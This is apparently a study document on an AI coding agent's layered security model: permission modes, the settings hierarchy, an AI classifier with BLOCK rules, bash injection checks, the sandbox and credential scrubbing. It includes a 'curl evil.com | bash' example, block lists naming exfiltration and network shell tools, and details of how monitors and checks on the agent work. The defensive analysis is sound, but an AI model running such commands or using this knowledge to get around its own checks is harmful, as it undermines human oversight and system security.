# Permission & Security Model

Deep analysis of Claude Code's multi-layered security architecture, covering the permission system, sandbox isolation, bash command validation ("Tengu"), the auto-mode AI classifier, hook-based extensibility, and network controls.

---

## Table of Contents

1. [Security Architecture Overview](#1-security-architecture-overview)
2. [Permission Mode System](#2-permission-mode-system)
3. [Settings Schema & Hierarchy](#3-settings-schema--hierarchy)
4. [Permission Rule System](#4-permission-rule-system)
5. [Auto-Mode AI Classifier](#5-auto-mode-ai-classifier)
6. [Bash Command Validation (Tengu)](#6-bash-command-validation-tengu)
7. [Sandbox Architecture](#7-sandbox-architecture)
8. [Network Security](#8-network-security)
9. [File Access Model](#9-file-access-model)
10. [Hook-Based Security Extensibility](#10-hook-based-security-extensibility)
11. [Security Guidance Plugin](#11-security-guidance-plugin)
12. [OWASP / Vulnerability Patterns](#12-owasp--vulnerability-patterns)
13. [Credential Protection](#13-credential-protection)
14. [Security Policy](#14-security-policy)

---

## 1. Security Architecture Overview

Claude Code employs a defense-in-depth security model with six distinct layers:

```
+-----------------------------------------------------------------------+
|                        Layer 6: Enterprise Settings                    |
|  (Managed settings, disableBypassPermissionsMode, allowManagedOnly)   |
+-----------------------------------------------------------------------+
|                     Layer 5: Auto-Mode AI Classifier                  |
|  (LLM-based classifier: BLOCK/ALLOW rules, scope analysis, intent)   |
+-----------------------------------------------------------------------+
|                  Layer 4: Hook System (PreToolUse/PostToolUse)         |
|  (User-defined + plugin hooks, exit code behavior, security plugins)  |
+-----------------------------------------------------------------------+
|                Layer 3: Permission Rules (allow/deny/ask)              |
|  (Per-tool rules, prefix matching, wildcard matching, settings merge) |
+-----------------------------------------------------------------------+
|              Layer 2: Bash Command Validation (Tengu)                  |
|  (Tree-sitter parsing, quote desync, injection detection, 23 checks) |
+-----------------------------------------------------------------------+
|              Layer 1: OS-Level Sandbox (Seatbelt / Landlock+seccomp)  |
|  (File system isolation, network filtering, process restrictions)     |
+-----------------------------------------------------------------------+
```

Each layer operates independently and any layer can block an action. The layers are evaluated from bottom to top: sandbox constraints are always enforced regardless of higher-layer decisions.

---

## 2. Permission Mode System

Claude Code supports 6 permission modes that control how tool invocations are handled:

### Mode Definitions

| Mode | Behavior | Use Case |
|------|----------|----------|
| `default` | Prompts user for approval on file edits and bash commands | Standard interactive use |
| `plan` | Analysis only; no file modifications allowed | Code review, exploration |
| `acceptEdits` | Auto-approves file edits (Read, Edit, Write); still prompts for Bash | Trusted editing sessions |
| `dontAsk` | Never prompts -- denies anything not pre-approved via `allow` rules | CI/CD, non-interactive use |
| `bypassPermissions` | Skips all permission prompts; auto-approves everything | Dangerous; requires explicit opt-in |
| `auto` | Uses an AI classifier to decide ALLOW vs BLOCK per tool call | Autonomous agent operation |

### Mode Selection

Modes are set via:
- `--permission-mode <mode>` CLI flag
- `permissions.defaultMode` in settings JSON
- SDK parameter `permissionMode` (JS SDK) / `permission_mode` (Python SDK)
- Interactive `/permissions` command during a session

### bypassPermissions Safety Gate

The `bypassPermissions` mode requires explicit opt-in:
- CLI: `--dangerously-skip-permissions` flag
- SDK: `allowDangerouslySkipPermissions: true` must accompany `permissionMode: "bypassPermissions"`
- Enterprise settings can disable this entirely: `"disableBypassPermissionsMode": "disable"`

### How Each Mode Resolves Tool Calls

```
Tool call arrives
       |
       v
  [Permission Mode?]
       |
  +----+----+----+----+----+----+
  |    |    |    |    |    |    |
default plan  acceptEdits dontAsk bypass auto
  |    |    |    |    |    |
  v    v    v    v    v    v
Check  Block  Auto-  Deny  Allow  AI
rules  writes approve unless all   Classifier
& ask  & edits edits  allow-       decides
user         (ask    listed
              bash)
```

---

## 3. Settings Schema & Hierarchy

### Settings File Hierarchy

Settings are loaded in order, with later files overriding earlier ones:

| File | Scope | Version Control | Purpose |
|------|-------|-----------------|---------|
| Enterprise managed settings | Organization | Managed deployment | Organization-wide policy |
| `~/.claude/settings.json` | User (global) | N/A | Personal preferences across all projects |
| `.claude/settings.json` | Project | Committed to git | Team-wide settings for this project |
| `.claude/settings.local.json` | Project (local) | Gitignored | Personal overrides for this project |

### Full Settings Schema

Based on the example settings files and the update-config skill's schema reference:

```json
{
  // Permission configuration
  "permissions": {
    "allow": ["Bash(npm:*)", "Edit(.claude)", "Read"],
    "deny": ["Bash(rm -rf:*)"],
    "ask": ["Write(/etc/*)"],
    "defaultMode": "default" | "plan" | "acceptEdits" | "dontAsk",
    "additionalDirectories": ["/extra/dir"],
    "disableBypassPermissionsMode": "disable"
  },

  // Enterprise-only: restrict user/project rule sources
  "allowManagedPermissionRulesOnly": true,
  "allowManagedHooksOnly": true,

  // Plugin marketplace restrictions
  "strictKnownMarketplaces": [],

  // Sandbox configuration (Bash tool only)
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "excludedCommands": [],
    "network": {
      "allowUnixSockets": [],
      "allowAllUnixSockets": false,
      "allowLocalBinding": false,
      "allowedDomains": [],
      "httpProxyPort": null,
      "socksProxyPort": null
    },
    "enableWeakerNestedSandbox": false
  },

  // Environment variables injected into tools
  "env": {
    "DEBUG": "true",
    "MY_API_KEY": "value"
  },

  // Model selection
  "model": "sonnet",
  "agent": "agent-name",
  "alwaysThinkingEnabled": true,

  // Attribution in commits and PRs
  "attribution": {
    "commit": "Custom commit trailer text",
    "pr": "Custom PR description text"
  },

  // MCP server configuration
  "enableAllProjectMcpServers": true,
  "enabledMcpjsonServers": ["server1"],
  "disabledMcpjsonServers": ["blocked-server"],

  // Plugin management
  "enabledPlugins": {
    "formatter@anthropic-tools": true
  },

  // Other settings
  "language": "japanese",
  "cleanupPeriodDays": 30,
  "respectGitignore": true,
  "spinnerTipsEnabled": true,
  "claudeMdExcludes": ["path/to/exclude"],
  "includeGitInstructions": true,
  "advisorModel": "model-id"
}
```

### Example Settings Profiles

**Lax (settings-lax.json)**: Minimal restrictions
- Disables `--dangerously-skip-permissions`
- Blocks plugin marketplaces
- No tool-level restrictions

**Strict (settings-strict.json)**: Maximum lockdown
- Everything in Lax, plus:
- Blocks user/project-defined permission rules (`allowManagedPermissionRulesOnly`)
- Blocks user/project-defined hooks (`allowManagedHooksOnly`)
- Denies WebSearch and WebFetch tools
- Requires approval for Bash tool
- Full sandbox network lockdown

**Bash Sandbox (settings-bash-sandbox.json)**: Sandbox-focused
- Blocks user/project-defined permission rules
- Sandbox enabled with all network restrictions
- No auto-allow for sandboxed bash
- No unsandboxed commands allowed

---

## 4. Permission Rule System

### Rule Syntax

Permission rules follow the format `ToolName(specifier)`:

```
"Bash(npm run test)"    -- Exact match
"Bash(git:*)"           -- Prefix wildcard: matches git status, git commit, etc.
"Read"                  -- Tool-only: allows all Read operations
"Edit(.claude)"         -- Path-based: allows edits in .claude directory
"Write(/etc/*)"         -- Glob pattern
```

### Rule Parsing

The rule parser (function `zH` in cli.js) extracts:
- `toolName`: The tool being controlled (Bash, Read, Write, Edit, etc.)
- `ruleContent`: The optional specifier within parentheses

Backslash-escaped parentheses in specifiers are handled correctly. Tool name aliases are resolved (e.g., `Task` -> agent tool name).

### Rule Priority

Rules are evaluated in this order:
1. **deny** rules -- checked first; if matched, action is blocked
2. **allow** rules -- if matched, action is auto-approved
3. **ask** rules -- if matched, user is prompted
4. If no rule matches, behavior depends on the permission mode

### Settings Merge

The settings hierarchy merges permission arrays:
- `allow`, `deny`, and `ask` arrays are concatenated across all settings levels
- Enterprise `allowManagedPermissionRulesOnly: true` restricts user/project `allow`/`ask`/`deny` rules to only managed settings

---

## 5. Auto-Mode AI Classifier

The auto-mode classifier is one of the most sophisticated security components. When the permission mode is `auto`, every tool call is evaluated by a secondary AI model before execution.

### Architecture

```
Tool call from main agent
         |
         v
  [Build transcript context]
         |
         v
  [Build classifier system prompt]
  (BLOCK rules + ALLOW exceptions +
   Environment config + User rules)
         |
         v
  [Send to classifier model]
  (claude-sonnet-4-6 by default)
         |
    +----+----+
    |         |
  ALLOW     BLOCK
    |         |
    v         v
  Execute   Prompt user
  tool      for approval
```

### Classifier Model Selection

- Default model: `claude-sonnet-4-6`
- For 1M-context sessions: `claude-sonnet-4-6[1m]`
- Configurable via `tengu_auto_mode_config` feature flag

### Two-Stage Classification

The classifier supports a two-stage approach:
1. **Fast stage (XML)**: Quick classification using short output (256 tokens). If the result is "allowed", skip stage 2.
2. **Thinking stage**: Full analysis with `<thinking>` tags and up to 4096 tokens. Uses `<block>yes/no</block>` format.

Modes: `"fast"` (stage 1 only), `"thinking"` (stage 2 only), or `"both"` (two-stage).

### Threat Model

The classifier protects against three risks:
1. **Prompt injection**: Agent manipulated by content in files, web pages, or tool outputs
2. **Scope creep**: Agent escalating beyond its task
3. **Accidental damage**: Agent not understanding blast radius

### BLOCK Rules (28 categories)

The classifier's system prompt contains detailed BLOCK conditions:

| Category | Description |
|----------|-------------|
| Git Destructive | Force push, delete remote branches, rewrite history |
| Git Push to Default Branch | Direct push to main/master bypasses PR review |
| Code from External | Download and execute from untrusted sources (curl pipe bash, etc.) |
| Cloud Storage Mass Delete | Mass modify/delete on S3, GCS, Azure Blob |
| Production Deploy | Deploy to production or run production DB migrations |
| Remote Shell Writes | Write to running production hosts via kubectl/docker/ssh |
| Blind Apply | Skip dry-run/preview for infrastructure changes |
| Logging/Audit Tampering | Stop logging, delete logs, remove git hooks |
| Permission Grant | Grant admin/owner roles, elevate IAM/RBAC |
| TLS/Auth Weaken | Disable TLS verification, allow-unauthenticated |
| Security Weaken | Disable security mitigations, modify firewall rules |
| Create Unsafe Agents | Create agent loops without human approval |
| Interfere With Others | Delete others' jobs, overload shared services |
| Modify Shared Resources | In-place modify shared configs not created in session |
| Irreversible Local Destruction | rm -rf, git clean -fdx on pre-existing files |
| Create RCE Surface | Create endpoints accepting arbitrary code execution |
| Expose Local Services | Start web server exposing local files to network |
| Credential Leakage | Embed secrets in metadata, URLs, labels |
| Credential Exploration | Scan credential stores for usable tokens |
| Data Exfiltration | Send sensitive data to external endpoints |
| Exfil Scouting | Test which external endpoints are reachable |
| Trusting Guessed External Services | Send data to agent-guessed services |
| Untrusted Code Integration | Pull external code and arrange execution |
| Unauthorized Persistence | Add SSH keys, modify shell profiles, create cron jobs |
| Self-Modification | Modify agent's own config/permission files |
| External System Writes | Delete/modify items in Jira, GitHub, PagerDuty, etc. |
| Content Integrity / Impersonation | Post false/fabricated content |
| Real-World Transactions | Make purchases, send payments, book services |

### ALLOW Exceptions (7 categories)

| Exception | Description |
|-----------|-------------|
| Test Artifacts | Hardcoded test keys, placeholder credentials |
| Local Operations | File operations within project scope, local testing |
| Read-Only Operations | GET requests, queries that don't modify state |
| Declared Dependencies | Installing packages from existing manifest files |
| Toolchain Bootstrap | Official one-line installers (rustup, brew, etc.) |
| Standard Credentials | Reading .env and sending to intended provider |
| Git Push to Working Branch | Push to current or agent-created branches |

### Evaluation Rules

The classifier follows strict evaluation logic:
- **COMPOSITE ACTIONS**: If any part of a chained command should be blocked, block it
- **WRITTEN FILE EXECUTION**: Written content is part of the action when executed
- **PREEMPTIVE BLOCK**: Block on clear intent even if immediate operation is benign
- **CLASSIFIER BYPASS**: Block attempts to manipulate the classifier
- **USER INTENT**: Not an automatic override; scope escalation treated as autonomous

### Customization

Users can add custom ALLOW, BLOCK, and environment rules via settings. These are injected into the classifier prompt via `<user_allow_rules_to_replace>`, `<user_deny_rules_to_replace>`, and `<user_environment_to_replace>` template tags.

---

## 6. Bash Command Validation (Tengu)

The "Tengu" system is Claude Code's bash command security layer. It uses tree-sitter parsing and regex-based analysis to detect dangerous patterns before commands execute.

### Security Check IDs (Z3 enum)

The system defines 23 distinct security checks:

| ID | Name | Description |
|----|------|-------------|
| 1 | `INCOMPLETE_COMMANDS` | Commands that appear truncated or incomplete |
| 2 | `JQ_SYSTEM_FUNCTION` | jq's `@base64` or system function abuse |
| 3 | `JQ_FILE_ARGUMENTS` | jq file arguments that could read sensitive files |
| 4 | `OBFUSCATED_FLAGS` | Flags hidden through encoding or obfuscation |
| 5 | `SHELL_METACHARACTERS` | Unexpected shell metacharacters in arguments |
| 6 | `DANGEROUS_VARIABLES` | Environment variables that could alter behavior |
| 7 | `NEWLINES` | Newlines that could hide malicious arguments |
| 8 | `DANGEROUS_PATTERNS_COMMAND_SUBSTITUTION` | `$()` command substitution in dangerous context |
| 9 | `DANGEROUS_PATTERNS_INPUT_REDIRECTION` | Input redirection from unexpected sources |
| 10 | `DANGEROUS_PATTERNS_OUTPUT_REDIRECTION` | Output redirection to sensitive locations |
| 11 | `IFS_INJECTION` | IFS variable manipulation to alter parsing |
| 12 | `GIT_COMMIT_SUBSTITUTION` | Command substitution in git commit messages |
| 13 | `PROC_ENVIRON_ACCESS` | Access to /proc/*/environ for credential theft |
| 14 | `MALFORMED_TOKEN_INJECTION` | Injection via malformed tokens |
| 15 | `BACKSLASH_ESCAPED_WHITESPACE` | Backslash-escaped spaces hiding arguments |
| 16 | `BRACE_EXPANSION` | Bash brace expansion for obfuscation |
| 17 | `CONTROL_CHARACTERS` | Non-printable control characters |
| 18 | `UNICODE_WHITESPACE` | Unicode whitespace to bypass checks |
| 19 | `MID_WORD_HASH` | Hash characters mid-word for comment injection |
| 20 | `ZSH_DANGEROUS_COMMANDS` | Zsh-specific commands (zmodload, ztcp, etc.) |
| 21 | `BACKSLASH_ESCAPED_OPERATORS` | Operators hidden behind backslash escaping |
| 22 | `COMMENT_QUOTE_DESYNC` | Quote characters inside comments that desync tracking |
| 23 | `QUOTED_NEWLINE` | Quoted newlines followed by hash-prefixed lines |

### Analysis Pipeline

```
Bash command input
       |
       v
  [Control character check] -- Check 17
       |
       v
  [Single-quoted backslash check]
       |
       v
  [Quote context extraction]
  (Remove quoted content to analyze structure)
       |
       v
  [Tree-sitter parse] -- Full AST analysis
       |
       |-- If tree-sitter available:
       |   [Structured command analysis]
       |   [Quote context from AST]
       |   [Dangerous pattern detection]
       |
       |-- Fallback:
       |   [Regex-based security checks]
       |
       v
  [Run check pipeline: 19 sequential checks]
       |
       v
  behavior: "passthrough" | "ask" | "allow"
```

### Check Behaviors

Each check returns one of:
- `"passthrough"` -- no concern detected, continue to next check
- `"ask"` -- suspicious pattern found, require user confirmation
- `"allow"` -- explicitly safe pattern (overrides later checks)

### Comment-Quote Desync Detection

A notable check prevents a class of injection attacks:

```bash
# This looks innocent but the ' in the comment
echo "safe command" # don't worry about this
echo 'malicious command'  # The quote from the comment desync'd
```

The system detects quote characters inside `#` comments that could desync the quote tracker, causing subsequent text to be misinterpreted.

### Zsh-Specific Protections

The system detects dangerous Zsh-specific commands:
- `zmodload`, `emulate`, `sysopen`, `sysread`, `syswrite`, `zpty`, `ztcp`, `zsocket`, `mapfile`
- `zf_rm`, `zf_mv`, `zf_ln`, `zf_chmod`, `zf_chown`, `zf_mkdir`, `zf_rmdir`
- `fc -e` (can execute arbitrary commands via editor)

### Tree-Sitter Integration

When available, tree-sitter provides:
- Full AST-based command analysis
- Accurate quote context tracking
- Detection of process substitution, heredocs, command substitution
- Verification against regex-based analysis (divergence logging)

---

## 7. Sandbox Architecture

### Platform Support

| Platform | Technology | Status |
|----------|-----------|--------|
| macOS | `sandbox-exec` (Seatbelt) | Primary |
| Linux | Landlock + seccomp + bubblewrap (bwrap) | Primary |
| Windows | Not supported | N/A |

### macOS Sandbox (Seatbelt)

On macOS, commands are wrapped with `sandbox-exec` using a custom Seatbelt profile:

**Environment variables set inside sandbox:**
```
SANDBOX_RUNTIME=1
TMPDIR=/tmp/claude (or CLAUDE_TMPDIR)
```

**File system access:**
- Working directory and project scope: read/write
- Home directory (limited paths): read-only for config
- `/tmp/claude`, `/private/tmp/claude`: read/write
- `~/.npm/_logs`, `~/.claude/debug`: read/write
- `/dev/stdout`, `/dev/stderr`, `/dev/null`, `/dev/tty`: allowed
- Everything else: denied by default

**Network domains (when configured):**
Default allowed local addresses:
```
localhost, 127.0.0.1, ::1, *.local, .local,
169.254.0.0/16, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16
```

Additional domains configurable via `sandbox.network.allowedDomains`.

### Sandbox Violation Monitoring

The system monitors sandbox violations in real-time:
- Captures `sandbox-exec` deny messages from the system log
- Tracks violations per command (via encoded command ID)
- Filters known benign violations (mDNSResponder, diagnosticd, analyticsd)
- Stores violations in a ring buffer (max 100 entries)
- UI can display violations via the `/sandbox` command

### Sandbox Decision Logic

```
Command arrives for execution
        |
        v
  [isSandboxingEnabled?] --No--> Execute without sandbox
        |
       Yes
        |
        v
  [dangerouslyDisableSandbox && areUnsandboxedCommandsAllowed?]
        |
       Yes --> Execute without sandbox
        |
       No
        |
        v
  [Is command excluded via sandbox.excludedCommands?]
        |
       Yes --> Execute without sandbox
        |
       No
        |
        v
  Execute inside sandbox (wrapWithSandbox)
```

### Excluded Commands

The `sandbox.excludedCommands` setting allows specific commands to bypass sandboxing:
- Supports exact match, prefix match, and wildcard patterns
- Commands are decomposed into sub-commands (handling `&&`, `||`, `;`, `|`)
- Each sub-command is checked against exclusion rules

---

## 8. Network Security

### Sandbox Network Configuration

```json
{
  "sandbox": {
    "network": {
      "allowUnixSockets": [],          // Specific Unix socket paths
      "allowAllUnixSockets": false,    // Allow all Unix socket connections
      "allowLocalBinding": false,      // Allow binding to local ports
      "allowedDomains": [],            // External domains to whitelist
      "httpProxyPort": null,           // HTTP proxy port for filtering
      "socksProxyPort": null           // SOCKS proxy port for filtering
    }
  }
}
```

### HTTP Proxy Filtering

When `httpProxyPort` is configured, Claude Code runs an HTTP proxy that:
- Intercepts all HTTP and HTTPS (via CONNECT) traffic
- Checks each connection against the domain allowlist
- Blocks disallowed connections with `HTTP 403` and header `X-Proxy-Error: blocked-by-allowlist`
- Supports MITM proxy routing for specific domains

### Credential Scrubbing

The `L06` module scrubs sensitive environment variables from subprocess environments:

```
ANTHROPIC_API_KEY, CLAUDE_CODE_OAUTH_TOKEN, ANTHROPIC_AUTH_TOKEN,
ANTHROPIC_FOUNDRY_API_KEY, ANTHROPIC_CUSTOM_HEADERS,
OTEL_EXPORTER_OTLP_HEADERS, AWS_SECRET_ACCESS_KEY, AWS_SESSION_TOKEN,
AWS_BEARER_TOKEN_BEDROCK, GOOGLE_APPLICATION_CREDENTIALS,
AZURE_CLIENT_SECRET, AZURE_CLIENT_CERTIFICATE_PATH,
ACTIONS_ID_TOKEN_REQUEST_TOKEN, ACTIONS_RUNTIME_TOKEN,
SSH_SIGNING_KEY, ALL_INPUTS, OVERRIDE_GITHUB_TOKEN, DEFAULT_WORKFLOW_TOKEN
```

These are removed from the environment when `CLAUDE_CODE_SUBPROCESS_ENV_SCRUB` is enabled.

---

## 9. File Access Model

### Project Scope

Files within the project directory (where the session started) are considered "in scope":
- Read operations on in-scope files are generally allowed
- Write operations depend on the permission mode

The `additionalDirectories` setting extends the scope:
```json
{
  "permissions": {
    "additionalDirectories": ["/extra/dir"]
  }
}
```

### Path Validation

The `WW8` function validates paths against the project scope:
- Normalizes paths (resolving symlinks, `/tmp` -> `/private/tmp` on macOS)
- Rejects paths outside project scope
- Rejects root-level paths (`/`, single-component paths)
- Handles macOS `/private/tmp` and `/private/var` transparently

### Directory Traversal Protection

The system prevents directory traversal:
- Symlinks are resolved to real paths before access
- Paths going above the project root are blocked
- `..` components are resolved before checking scope
- The working directory is tracked and reset when it drifts outside project scope

### File Read Limits

- Maximum file size: configurable via `tengu_amber_wren` feature flag (default: `ga8` constant)
- Maximum output tokens: configurable, default ~25,000 tokens
- PDF files: max size limit, page-range reading for large PDFs
- Tool results that exceed thresholds are persisted to disk and replaced with a preview

---

## 10. Hook-Based Security Extensibility

### Hook Types

| Hook Event | Timing | Purpose |
|------------|--------|---------|
| `PreToolUse` | Before tool execution | Validate, modify, or block tool calls |
| `PostToolUse` | After tool execution | Inspect results, trigger follow-up actions |
| `CwdChanged` | When working directory changes | Update watchers, run scripts |
| `FileChanged` | When watched files change | Re-run validation, update state |

### Hook Configuration

Hooks are defined in settings JSON:

```json
{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash|Edit|Write",
        "hooks": [
          {
            "type": "command",
            "command": "python3 /path/to/hook.py"
          }
        ]
      }
    ]
  }
}
```

### Hook Input/Output Protocol

Hooks receive JSON on stdin:

```json
{
  "session_id": "abc123",
  "tool_name": "Edit",
  "tool_input": {
    "file_path": "/path/to/file",
    "new_string": "replacement content"
  }
}
```

### Exit Code Behavior (PreToolUse)

| Exit Code | Behavior | Description |
|-----------|----------|-------------|
| 0 | Allow | Tool proceeds normally |
| 2 | Block | Tool execution is blocked; stderr shown to agent |
| Other | Error | Hook failure; tool may proceed with warning |

### Enterprise Hook Controls

- `allowManagedHooksOnly: true` prevents user/project-defined hooks
- Only hooks from enterprise managed settings are respected
- This prevents users from installing hooks that could bypass security policies

### Matcher Syntax

Hook matchers use pipe-separated tool names:
```
"Bash|Edit|Write"     -- Match any of these tools
"Edit|Write|MultiEdit" -- Match file modification tools
"*"                    -- Match all tools (if supported)
```

---

## 11. Security Guidance Plugin

Located at: `/Users/jamesyong/Projects/project100/research/claude-code-study/repo/plugins/security-guidance/`

### Architecture

The security guidance plugin is a PreToolUse hook that warns about security anti-patterns in file edits:

```
hooks.json
  |
  +--> PreToolUse hook
         |
         +--> Matcher: "Edit|Write|MultiEdit"
         +--> Command: security_reminder_hook.py
```

### Security Patterns Detected

| Pattern | Trigger | Risk |
|---------|---------|------|
| `github_actions_workflow` | Path contains `.github/workflows/` | Command injection via untrusted inputs |
| `child_process_exec` | Content contains `exec(`, `execSync(` | Shell injection in Node.js |
| `new_function_injection` | Content contains `new Function` | Code injection |
| `eval_injection` | Content contains `eval(` | Arbitrary code execution |
| `react_dangerously_set_html` | Content contains `dangerouslySetInnerHTML` | XSS vulnerability |
| `document_write_xss` | Content contains `document.write` | XSS and performance issues |
| `innerHTML_xss` | Content contains `.innerHTML =` | XSS vulnerability |
| `pickle_deserialization` | Content contains `pickle` | Arbitrary code execution (Python) |
| `os_system_injection` | Content contains `os.system` | Shell injection (Python) |

### Session-Scoped Warning Deduplication

The plugin uses a session-scoped state file (`~/.claude/security_warnings_state_{session_id}.json`) to:
- Track which warnings have been shown per file+rule combination
- Show each warning only once per session
- Automatically clean up state files older than 30 days (10% probability per invocation)

### Behavior

- First encounter: Exits with code 2 (block) and prints the warning to stderr
- Subsequent encounters: Exits with code 0 (allow) silently
- Disabled by setting `ENABLE_SECURITY_REMINDER=0` environment variable

---

## 12. OWASP / Vulnerability Patterns

The security model addresses multiple OWASP categories:

### Injection Prevention
- **Command Injection**: 23 Tengu checks for bash command manipulation
- **Shell Injection**: The security guidance plugin warns about `child_process.exec()` and recommends `execFile` instead
- **Code Injection**: Detection of `eval()`, `new Function()`, `os.system()`
- **SQL Injection**: Covered by the auto-mode classifier's "Create RCE Surface" BLOCK rule

### XSS Prevention
- `dangerouslySetInnerHTML` detection with DOMPurify recommendation
- `document.write()` flagged with DOM manipulation alternatives
- `.innerHTML =` detection with `textContent` recommendation

### Deserialization Attacks
- Python `pickle` detection with JSON alternative recommendation
- Auto-mode classifier blocks `yaml.unsafe_load` and similar

### Supply Chain Security
- Auto-mode classifier blocks installing agent-chosen packages (typosquat risk)
- Declared Dependencies exception only allows packages already in manifest files
- External code integration blocked unless from trusted repo

### Credential Security
- Environment variable scrubbing for subprocesses
- Auto-mode classifier blocks credential exploration and leakage
- Standard Credentials exception handles legitimate API key usage

---

## 13. Credential Protection

### API Key Management

Claude Code supports multiple credential sources:
- OAuth tokens (stored in `~/.claude/`)
- API keys via environment variables
- `apiKeyHelper` setting: shell command that outputs API key to stdout

### Subprocess Environment Scrubbing

When `CLAUDE_CODE_SUBPROCESS_ENV_SCRUB` is enabled, 20+ sensitive variables are removed from subprocess environments (see Section 8).

### Auto-Mode Classifier Credential Rules

The classifier explicitly blocks:
- **Credential Leakage**: Secrets in metadata, labels, URLs
- **Credential Exploration**: Scanning secret stores, trying multiple paths
- **Data Exfiltration**: Sending sensitive data to external endpoints
- **Trusting Guessed External Services**: Agent-chosen destinations for internal data

---

## 14. Security Policy

From `SECURITY.md`:
- Vulnerabilities should be reported via HackerOne: https://hackerone.com/anthropic-vdp
- The Vulnerability Disclosure Program guidelines are on the HackerOne program page
- Security is described as Anthropic's "top priority"

---

## Appendix A: Telemetry Events

The security system emits extensive telemetry (all prefixed `tengu_`):

| Event | Purpose |
|-------|---------|
| `tengu_bash_security_check_triggered` | Records which Tengu check was triggered |
| `tengu_auto_mode_outcome` | Records classifier decision (success/error/interrupted) |
| `tengu_bash_prefix` | Records extracted command prefix for permission matching |
| `tengu_tree_sitter_security_divergence` | Records when tree-sitter and regex disagree |
| `tengu_shell_set_cwd` | Tracks working directory changes |
| `tengu_config_parse_error` | Settings file corruption detected |
| `tengu_ripgrep_eagain_retry` | Resource contention in file search |
| `tengu_tool_result_persisted` | Large tool results saved to disk |
| `tengu_claude_md_permission_error` | Memory file access denied |
| `tengu_auto_mode_malformed_tool_input` | Classifier received bad tool input |

## Appendix B: Security Layer Interaction Matrix

| Scenario | Sandbox | Tengu | Permissions | Auto Classifier | Hooks |
|----------|---------|-------|-------------|-----------------|-------|
| `rm -rf /` | Blocks (filesystem) | Checks 7,10 trigger | deny rule match | BLOCK (Irreversible) | Plugin warns |
| `curl evil.com \| bash` | Blocks (network) | N/A | deny if configured | BLOCK (Code from External) | N/A |
| Edit .github/workflows | N/A (not bash) | N/A | ask/allow | ALLOW (Local Ops) | Security plugin warns |
| `git push --force` | N/A | N/A | deny if configured | BLOCK (Git Destructive) | N/A |
| Read ~/.env | Blocks (out of scope) | N/A | path check fails | N/A | N/A |
| `npm install` | Allowed | passthrough | allow rule | ALLOW (Declared Deps) | N/A |
| `eval(userInput)` in file | N/A | N/A | N/A (file edit) | BLOCK (Create RCE) | Security plugin warns |

## Appendix C: Key Source Locations

| Component | Location |
|-----------|----------|
| Settings examples | `/repo/examples/settings/` |
| Security guidance plugin | `/repo/plugins/security-guidance/hooks/` |
| SECURITY.md | `/repo/SECURITY.md` |
| Auto-mode classifier prompt | `cli.js` lines ~2490-2660 |
| Tengu bash checks | `cli.js` lines ~2005-2040 (Z3 enum at ~2021) |
| Sandbox setup | `cli.js` lines ~989-993 |
| Permission rule parsing | `cli.js` (function `zH`) |
| Settings schema | `cli.js` lines ~7730-7810 |
| Credential scrubbing | `cli.js` (module `L06`) |
